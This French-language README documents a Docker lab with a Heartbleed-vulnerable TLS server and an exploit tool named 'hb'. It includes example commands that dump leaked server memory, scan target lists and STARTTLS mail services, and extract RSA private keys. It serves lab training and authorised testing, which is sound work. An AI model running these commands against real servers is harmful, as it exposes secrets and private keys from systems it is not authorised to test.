# README — heartbleed-box


> **Cadre d’utilisation :** utilisez cet environnement et l’outil `hb` uniquement sur des systèmes isolés, des laboratoires de test ou des cibles pour lesquelles vous disposez d’une autorisation explicite.


`hb` permet de tester et d’exploiter **CVE-2014-0160 (Heartbleed)** afin d’inspecter la mémoire retournée par un service TLS vulnérable et, éventuellement, d’extraire une clé privée RSA.


Heartbleed est une vulnérabilité de lecture hors limites (*buffer over-read*) affectant les implémentations TLS et DTLS d’OpenSSL 1.0.1 antérieures à 1.0.1g. Elle peut permettre à un attaquant distant d’obtenir des informations sensibles présentes dans la mémoire du processus, notamment des clés privées. [NVD — CVE-2014-0160](https://nvd.nist.gov/vuln/detail/CVE-2014-0160)


## 1. Construire et démarrer l’image Docker (LE SERVEUR)


### Construire l’image locale


Depuis le répertoire contenant le `Dockerfile` :


```bash
docker build -t heartbleed-box:latest .
```


### Vérifier le nom et le tag de l’image construite


```bash
docker images
```


### Démarrer le conteneur


```bash
./run.sh
```

#### pour windows : 

```bash
docker run -it --rm -p <ip du serveur>:4433:4433 --memory=512m --memory-swap=512m --name heartbleed-box heartbleed-box:latest
```

### Vérifier que le conteneur tourne et consulter les logs


```bash
docker ps -a
docker logs -f heartbleed-box
```


### Arrêter et nettoyer le conteneur (optionnel)


```bash
docker stop heartbleed-box
docker rm heartbleed-box
```


## 2. Utilisation de `hb`


`hb` est un exécutable issu de PyInstaller permettant de tester et d’exploiter CVE-2014-0160 afin d’inspecter la mémoire retournée et de tenter d’extraire une clé privée RSA.


### Syntaxe générale


```bash
./hb <serveur> [options]
```

#### pour windows :
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb <serveur> [options]
```


### Options disponibles


| Option | Description |
|---|---|
| `-h`, `--help` | Affiche l’aide et quitte. |
| `-p PORT`, `--port=PORT` | Port TCP cible. Défaut : `443`. |
| `-l LEN`, `--length=LEN` | Taille de la charge mémoire à demander. Défaut : `0x4000`. |
| `-n NUM`, `--num=NUM` | Nombre de connexions. Défaut : `1`. |
| `-s`, `--starttls` | Envoie `STARTTLS` pour SMTP, POP, IMAP, FTP, etc. |
| `-f FILEIN`, `--filein=FILEIN` | Fichier d’entrée contenant des cibles, une par ligne : `IP`, `hôte`, `IP:port` ou `hôte:port`. |
| `-v`, `--verbose` | Sortie verbeuse. |
| `-x`, `--hexdump` | Affiche un dump hexadécimal. |
| `-r RAWOUTFILE`, `--rawoutfile=RAWOUTFILE` | Enregistre les données brutes au format binaire. |
| `-a ASCIIOUTFILE`, `--asciioutfile=ASCIIOUTFILE` | Enregistre les données ASCII au format texte. |
| `-d`, `--donotdisplay` | Masque l’affichage des données à l’écran, pratique lors de l’extraction d’une clé. |
| `-e`, `--extractkey` | Tente d’extraire la clé privée RSA. Nécessite `openssl` et `pyasn1`. |


## 3. Exemples de commandes `hb`


### Test simple sur le conteneur local


Le port mappé est `4433` :


```bash
./hb ip_du_serveur -p 4433 -v
```

#### pour windows :
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb <serveur> ip_du_serveur -p 4433 -v
```


### Scan avec plusieurs connexions et ajustement de la longueur mémoire


```bash
./hb ip_du_serveur -p 4433 -l 0x4000 -n 20 -v
```
#### pour windows :
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb ip_du_serveur -p 4433 -l 0x4000 -n 20 -v
```

### Scan d’une liste de cibles depuis un fichier


Créez un fichier `targets.txt`, par exemple :


```text
192.168.1.10:4433
```


Puis lancez :


```bash
./hb -f targets.txt -n 10 -v
```

#### pour windows :
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb -f targets.txt -n 10 -v
```


### Test sur un service nécessitant STARTTLS


Exemple avec SMTP :


```bash
./hb mail.exemple.local -p 25 -s -v
```

#### pour windows :
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb mail.exemple.local -p 25 -s -v
```


### Sauvegarde des données brutes, ASCII et hexdump


```bash
./hb ip_du_serveur -p 4433 -n 50 -x -r dump_brut.bin -a dump_ascii.txt
```

#### pour windows :
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb ip_du_serveur -p 4433 -n 50 -x -r dump_brut.bin -a dump_ascii.txt
```


### Extraction de clé privée RSA sans encombrer le terminal


```bash
./hb ip_du_serveur -p 4433 -n 200 -d -e -r mem_capture.bin
```

#### pour windows :
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb ip_du_serveur -p 4433 -n 200 -d -e -r mem_capture.bin
```




## Références


- [NVD — CVE-2014-0160](https://nvd.nist.gov/vuln/detail/CVE-2014-0160)
- [CERT-FR — CERTFR-2014-AVI-156](https://www.cert.cyber.gouv.fr/avis/CERTFR-2014-AVI-156)
- [CISA — OpenSSL Heartbleed Vulnerability](https://www.cisa.gov/news-events/alerts/2014/04/08/openssl-heartbleed-vulnerability-cve-2014-0160)
